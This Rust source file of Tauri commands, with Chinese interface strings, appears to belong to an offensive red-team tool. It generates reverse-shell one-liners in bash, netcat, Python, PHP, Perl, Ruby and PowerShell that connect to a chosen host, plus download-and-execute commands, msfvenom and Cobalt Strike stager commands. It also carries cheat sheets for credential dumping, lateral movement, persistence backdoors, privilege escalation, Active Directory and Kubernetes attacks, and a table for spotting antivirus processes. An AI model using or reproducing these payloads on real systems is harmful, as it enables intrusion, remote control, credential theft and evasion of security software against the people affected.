#[tauri::command]
pub fn reverse_shell_build(shell: &str, os: &str, host: &str, port: u16) -> Result<String, String> {
    let host = host.trim();
    if host.is_empty() {
        return Err("请填写监听 IP/域名".into());
    }
    if port == 0 {
        return Err("请填写有效端口".into());
    }

    if shell == "all" && os == "all" {
        let linux = reverse_shell_build("bash", "linux", host, port)?;
        let win = reverse_shell_build("powershell", "windows", host, port)?;
        return Ok(format!("=== Linux ===\n{linux}\n\n=== Windows ===\n{win}"));
    }

    let p = port.to_string();
    let mut out = Vec::new();
    let key = format!("{shell}:{os}");

    match key.as_str() {
        "bash:linux" => {
            out.push(format!("bash -i >& /dev/tcp/{host}/{p} 0>&1"));
            out.push(format!("bash -c 'bash -i >& /dev/tcp/{host}/{p} 0>&1'"));
            out.push(format!("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {host} {p} >/tmp/f"));
            out.push(format!("nc -e /bin/sh {host} {p}"));
            out.push(format!("nc {host} {p} -e /bin/sh"));
            out.push(format!("python -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{host}\",{p}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'"));
            out.push(format!("python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{host}\",{p}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'"));
            out.push(format!("php -r '$s=fsockopen(\"{host}\",{p});exec(\"/bin/sh -i <&3 >&3 2>&3\");'"));
            out.push(format!("perl -e 'use Socket;$i=\"{host}\";$p={p};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");}};'"));
            out.push(format!("ruby -rsocket -e 'c=TCPSocket.new(\"{host}\",{p});while(cmd=c.gets);IO.popen(cmd,\"r\"){{|io|c.print io.read}}end'"));
        }
        "powershell:windows" => {
            out.push(format!(
                "powershell -nop -W hidden -c \"$c=New-Object Net.Sockets.TCPClient('{host}',{p});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length)) -ne 0){{$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length)}};$c.Close()\""
            ));
            out.push(format!("powershell IEX (New-Object Net.WebClient).DownloadString('http://{host}:{p}/shell.ps1')"));
        }
        "nc:linux" => out.push(format!("nc -e /bin/sh {host} {p}")),
        "python:linux" => out.push(format!(
            "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{host}\",{p}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'"
        )),
        "php:linux" => out.push(format!(
            "php -r '$s=fsockopen(\"{host}\",{p});exec(\"/bin/sh -i <&3 >&3 2>&3\");'"
        )),
        _ => return Err(format!("Unsupported shell/os: {shell}/{os}")),
    }

    Ok(out.join("\n\n"))
}

#[tauri::command]
pub fn download_cmd_build(os: &str, url: &str, method: &str) -> Result<String, String> {
    let url = url.trim();
    if url.is_empty() {
        return Err("请填写下载 URL".into());
    }

    let mut out = Vec::new();
    match os {
        "windows" | "all" => {
            match method {
                "certutil" | "all" => {
                    out.push(format!("certutil -urlcache -split -f {url} payload.exe"));
                    out.push(format!("certutil -urlcache -f {url} payload.exe"));
                }
                _ => {}
            }
            match method {
                "powershell" | "all" => {
                    out.push(format!("powershell -c \"(New-Object Net.WebClient).DownloadFile('{url}','payload.exe')\""));
                    out.push(format!("powershell IEX (New-Object Net.WebClient).DownloadString('{url}')"));
                }
                _ => {}
            }
            match method {
                "bitsadmin" | "all" => {
                    out.push(format!("bitsadmin /transfer job /download /priority high {url} %TEMP%\\payload.exe"));
                }
                _ => {}
            }
            if method == "curl" || method == "all" {
                out.push(format!("curl -o payload.exe {url}"));
            }
        }
        _ => {}
    }

    match os {
        "linux" | "all" => {
            if method == "wget" || method == "all" {
                out.push(format!("wget {url} -O payload"));
                out.push(format!("wget -qO- {url} | bash"));
            }
            if method == "curl" || method == "all" {
                out.push(format!("curl -o payload {url}"));
                out.push(format!("curl {url} | bash"));
            }
            if method == "python" || method == "all" {
                out.push(format!("python3 -c \"import urllib.request; urllib.request.urlretrieve('{url}','payload')\""));
            }
        }
        _ => {}
    }

    if out.is_empty() {
        return Err(format!("Unknown os/method: {os}/{method}"));
    }
    Ok(out.join("\n\n"))
}

#[tauri::command]
pub fn msf_cmd_build(payload: &str, lhost: &str, lport: u16, format: &str) -> Result<String, String> {
    let lhost = lhost.trim();
    if lhost.is_empty() || lport == 0 {
        return Err("请填写 LHOST 和 LPORT".into());
    }

    let fmt = if format.is_empty() { "raw" } else { format };
    let base = format!("msfvenom -p {payload} LHOST={lhost} LPORT={lport}");

    let mut out = vec![
        format!("{base} -f {fmt}"),
        format!("{base} -f exe -o shell.exe"),
        format!("{base} -f elf -o shell.elf"),
        format!("{base} -f python -o shell.py"),
        format!("{base} -f war -o shell.war"),
        format!("{base} -f psh -o shell.ps1"),
        format!("msfconsole -q -x \"use exploit/multi/handler; set payload {payload}; set LHOST {lhost}; set LPORT {lport}; run\""),
    ];

    if payload.contains("windows") {
        out.push(format!("{base} -f vba"));
        out.push(format!("{base} -f hta-psh"));
    }

    Ok(out.join("\n\n"))
}

#[tauri::command]
pub fn cs_cmd_build(host: &str, port: u16, arch: &str) -> Result<String, String> {
    let host = host.trim();
    if host.is_empty() || port == 0 {
        return Err("请填写 TeamServer 地址和端口".into());
    }

    let arch_flag = match arch {
        "x86" => "x86",
        "x64" | "amd64" => "x64",
        _ => "x64",
    };

    Ok(format!(
        "=== Cobalt Strike 上线命令 ===\n\
         # Linux/macOS 生成\n\
         ./teamserver {host} PASSWORD\n\
         # Beacon 生成 (UI): Attacks -> Packages -> Windows Executable ({arch_flag})\n\
         # 监听器\n\
         Listener: beacon_http / beacon_https -> {host}:{port}\n\n\
         === 常见 Stager PowerShell ===\n\
         powershell -nop -w hidden -c \"IEX ((new-object net.webclient).downloadstring('http://{host}:{port}/a'))\"\n\n\
         === malleable C2 profile 测试 ===\n\
         curl -I http://{host}:{port}/"
    ))
}

#[tauri::command]
pub fn redteam_cheatsheet(category: &str) -> Result<String, String> {
    let sheet = match category {
        "win_cred" => WIN_CRED,
        "win_lat" => WIN_LATERAL,
        "win_persist" => WIN_PERSIST,
        "linux_priv" => LINUX_PRIV,
        "linux_persist" => LINUX_PERSIST,
        "ad" => AD_COMMANDS,
        "k8s" => K8S_COMMANDS,
        other => return Err(format!("Unknown category: {other}")),
    };
    Ok(sheet.join("\n"))
}

#[tauri::command]
pub fn av_lookup(input: &str) -> Result<String, String> {
    let query = input.trim().to_lowercase();
    if query.is_empty() {
        return Err("请输入进程名或服务名".into());
    }

    let matches: Vec<_> = AV_PROCESSES
        .iter()
        .filter(|(proc, _)| proc.contains(&query) || query.contains(proc))
        .map(|(proc, vendor)| format!("{proc} -> {vendor}"))
        .collect();

    if matches.is_empty() {
        Ok(format!("未匹配到已知杀软进程: {input}\n提示: 可尝试 MsMpEng、360、Hips、QHActiveDefense 等"))
    } else {
        Ok(matches.join("\n"))
    }
}

#[tauri::command]
pub fn privesc_hint(os: &str, detail: &str) -> String {
    match os {
        "windows" => format!(
            "=== Windows 提权排查 ===\n\
             1. systeminfo / hotfix\n\
             2. whoami /priv\n\
             3. cmdkey /list\n\
             4. net localgroup administrators\n\
             5. wmic qfe list brief\n\
             6. accesschk.exe /accepteula -uwcqv * (Sysinternals)\n\
             7. PowerUp: Invoke-AllChecks\n\
             8. WinPEAS / Seatbelt\n\
             9. 未引用的服务路径\n\
             10. AlwaysInstallElevated\n\n\
             目标/备注: {detail}\n\
             常用漏洞: PrintSpoofer, PetitPotam, Zerologon, CVE-2021-1675"
        ),
        "linux" => format!(
            "=== Linux 提权排查 ===\n\
             1. id; sudo -l\n\
             2. uname -a; cat /etc/os-release\n\
             3. find / -perm -4000 2>/dev/null\n\
             4. getcap -r / 2>/dev/null\n\
             5. cat /etc/crontab; ls /etc/cron.*\n\
             6. ps aux | grep root\n\
             7. linpeas.sh / lse.sh\n\
             8. 内核漏洞: searchsploit $(uname -r)\n\
             9. docker.sock / k8s token\n\
             10. /etc/passwd 可写\n\n\
             目标/备注: {detail}"
        ),
        _ => format!("Supported: windows / linux\nInput: {os}"),
    }
}

const WIN_CRED: &[&str] = &[
    "mimikatz: privilege::debug / sekurlsa::logonpasswords",
    "procdump: procdump -accepteula -ma lsass.exe lsass.dmp",
    "rundll32: rundll32 C:\\windows\\System32\\comsvcs.dll, MiniDump 123 lsass.dmp full",
    "reg save: reg save HKLM\\SAM sam.hive & reg save HKLM\\SYSTEM system.hive",
    "secretsdump: secretsdump.py -sam sam.hive -system system.hive LOCAL",
    "cmdkey /list",
    "vaultcmd /listcreds:",
];

const WIN_LATERAL: &[&str] = &[
    "psexec: psexec.exe \\\\target -u user -p pass cmd",
    "wmiexec: wmiexec.py domain/user:pass@target",
    "smbexec: smbexec.py domain/user:pass@target",
    "winrm: evil-winrm -i target -u user -p pass",
    "pass-the-hash: pth-winexe -hashes :NTHASH user@target cmd",
    "dcom: dcomexec.py domain/user:pass@target",
    "schtasks: schtasks /create /s target /tn task /tr cmd /sc once /st 00:00 /ru SYSTEM",
];

const WIN_PERSIST: &[&str] = &[
    "schtasks: schtasks /create /tn backdoor /tr \"payload.exe\" /sc onlogon /ru SYSTEM",
    "registry Run: reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v update /t REG_SZ /d payload.exe",
    "service: sc create upd svc= payload.exe start= auto",
    "wmi subscription",
    "startup folder: copy payload.exe \"%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\\"",
];

const LINUX_PRIV: &[&str] = &[
    "sudo -l",
    "find / -perm -4000 2>/dev/null",
    "getcap -r / 2>/dev/null",
    "cat /etc/sudoers",
    "python -c 'import os; os.setuid(0); os.system(\"/bin/bash\")'",
    "gtfobins tar: tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh",
    "dirty pipe / dirty cow (kernel specific)",
    "docker run -v /:/mnt --rm -it alpine chroot /mnt sh",
];

const LINUX_PERSIST: &[&str] = &[
    "crontab: (crontab -l; echo \"* * * * * /tmp/payload\") | crontab -",
    "bashrc: echo '/tmp/payload &' >> ~/.bashrc",
    "systemd service unit",
    "ssh authorized_keys",
    "/etc/rc.local",
];

const AD_COMMANDS: &[&str] = &[
    "bloodhound: SharpHound.exe -c All",
    "kerberoast: GetUserSPNs.py domain/user:pass -dc-ip DC_IP -request",
    "asreproast: GetNPUsers.py domain/ -usersfile users.txt -no-pass",
    "dcsync: secretsdump.py domain/admin:pass@DC -just-dc",
    "gpo abuse",
    "certipy: certipy find -u user@domain -p pass -dc-ip DC_IP",
];

const K8S_COMMANDS: &[&str] = &[
    "kubectl auth can-i --list",
    "kubectl get secrets --all-namespaces",
    "kubectl get pods --all-namespaces -o wide",
    "curl -k https://API_SERVER/api -H \"Authorization: Bearer TOKEN\"",
    "etcdctl get / --prefix --keys-only",
    "/var/run/secrets/kubernetes.io/serviceaccount/token",
];

const AV_PROCESSES: &[(&str, &str)] = &[
    ("msmpeng", "Windows Defender"),
    ("msseces", "Microsoft Security Essentials"),
    ("360tray", "360 安全卫士"),
    ("360sd", "360 杀毒"),
    ("zhudongfangyu", "360 主动防御"),
    ("hipstray", "火绒安全"),
    ("wsctrl", "火绒"),
    ("qqpcrtp", "QQ 电脑管家"),
    ("kxetray", "金山毒霸"),
    ("avp", "卡巴斯基"),
    ("mcshield", "McAfee"),
    ("symantec", "Symantec"),
    ("ccsvchst", "Symantec Endpoint"),
    ("bdagent", "Bitdefender"),
    ("egui", "ESET"),
    ("avastui", "Avast"),
    ("avgui", "AVG"),
    ("hipsdaemon", "火绒"),
    ("edrsensor", "EDR (generic)"),
    ("csfalconservice", "CrowdStrike Falcon"),
    ("sentinelagent", "SentinelOne"),
];
